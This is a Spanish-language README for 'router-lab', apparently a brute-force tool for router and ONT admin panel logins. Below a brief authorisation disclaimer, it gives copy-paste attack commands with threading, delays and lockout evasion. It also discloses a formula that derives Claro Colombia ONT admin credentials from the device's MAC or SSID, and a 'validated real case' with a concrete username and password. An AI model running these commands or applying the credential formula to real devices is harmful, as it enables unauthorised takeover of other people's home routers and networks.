# router-lab

Auditoría de credenciales de paneles de administración de routers (CPE/ONT).
**Solo contra equipos propios o con autorización escrita del titular.**

Proyecto separado del laboratorio de SQLi (`../sqli-lab/`); es autónomo y no
importa nada de allí.

## Contenido

| Ruta | Qué es |
|---|---|
| `routerbrute.py` | herramienta de fuerza bruta de login (formulario HTML con CSRF o HTTP Basic) |
| `routerbrute.md` | documentación completa: flujo, perfiles por operador, generación de diccionarios y catálogo de comandos |
| `comandos.md` | chuleta con la lista de comandos listos para copiar y pegar |
| `wordlists/` | diccionarios públicos de credenciales por defecto para routers (ver `wordlists/README.md`) |

## Requisitos

- Python 3.9+ con `requests` (y `urllib3`, incluidas).
- Estar en la misma red/segmento que el router o tener acceso a su panel.

## Inicio rápido

```bash
cd router-lab

# 1) identificar operador/fabricante (solo GET, no prueba claves)
python3 routerbrute.py -u https://192.168.1.1/ --detect

# 2) ver el diccionario que se generaría y cuántas combinaciones hay
python3 routerbrute.py -u http://192.168.1.1 --mac 00:11:22:C1:08:4D --gen

# 3) ataque con perfil del operador detectado automáticamente
python3 routerbrute.py -u https://192.168.1.1/ --isp auto --mac 22B6D2 \
    --threads 4 --delay 0.3 --stop-on-lockout

# 4) caso real ya validado: ONT Skyworth de Claro Colombia
#    https://192.168.40.1/ → usuario Wifi@22B6D2 / clave W1f1s3t.B6D2
python3 routerbrute.py -u https://192.168.40.1/ --ssid <SSID-Claro-22B6D2> --isp claro

# 5) flujo automático: identifica la MAC del router, normaliza los últimos
#    6 hex, detecta operador/fabricante y prueba primero las credenciales
#    derivadas (Claro: Wifi@<MAC6> / W1f1s3t.<MAC4>)
python3 routerbrute.py -u https://192.168.40.1/cgi-bin/index2.asp --auto \
    --threads 2 --delay 0.3 --stop-on-lockout

# 6) probar SOLO las derivadas de la MAC (sin recorrer el diccionario grande)
python3 routerbrute.py -u https://192.168.40.1/cgi-bin/index2.asp --derive \
    --threads 2 --delay 0.3 --stop-on-lockout
```

## Notas clave

- **Flujo automático** (`--auto`): obtiene la MAC del router (panel, SSID o
  tabla de vecinos/ARP), la normaliza a sus últimos 6 hex, identifica
  operador/fabricante y prueba primero las credenciales derivadas
  (`Wifi@<MAC6>` / `W1f1s3t.<MAC4>` en Claro), con variantes ±1..±3 del último
  dígito por si la MAC L2 no coincide con la usada por el operador.
- **Solo derivadas** (`--derive`, alias `--only-derived`): mismo flujo de MAC
  y operador, pero prueba **únicamente** las plantillas derivadas de la
  MAC/SSID (p.ej. ~82 combinaciones en Claro) y termina, sin listas fijas,
  genéricas ni CSV.
- **Perfiles por ISP** (`ISP_PROFILES`): plantillas derivadas de la MAC/SSID y
  huellas para detectar el operador. Claro Colombia (Skyworth/SDMC/Huawei):
  usuario `Wifi@{MAC6}`, contraseña `W1f1s3t.{MAC4}`. Tigo/UNE, Movistar, ETB,
  WOM y Virgin también incluidos.
- **MAC desde el SSID**: si el SSID termina en 6 dígitos hexadecimales se usan
  como `MAC6` (`--mac` o `--ssid Claro-22B6D2`).
- **TLS antiguo**: cliente HTTPS con TLS 1.2 legacy y `SECLEVEL=0` para ONTs
  que OpenSSL moderno rechaza.
- **Éxito**: detecta redirecciones, textos y marcadores JS (`userPSWST(1)`,
  `"success":true`, `login_ok = 1`), y confirma el hallazgo con sesión nueva.
- **Ritmo**: `--threads`, `--delay`, `--jitter`, `--max-attempts`,
  `--stop-on-lockout`/`--lockout-wait`.
- **CSV**: `--csv` acepta ruta o alias (`many-passwords`, `defaultcreds`,
  `drumworks`, `seclists`); `--users-file`/`--passwords-file` para ficheros.

Documentación detallada: [`routerbrute.md`](routerbrute.md).
Lista de comandos para copiar y pegar: [`comandos.md`](comandos.md).
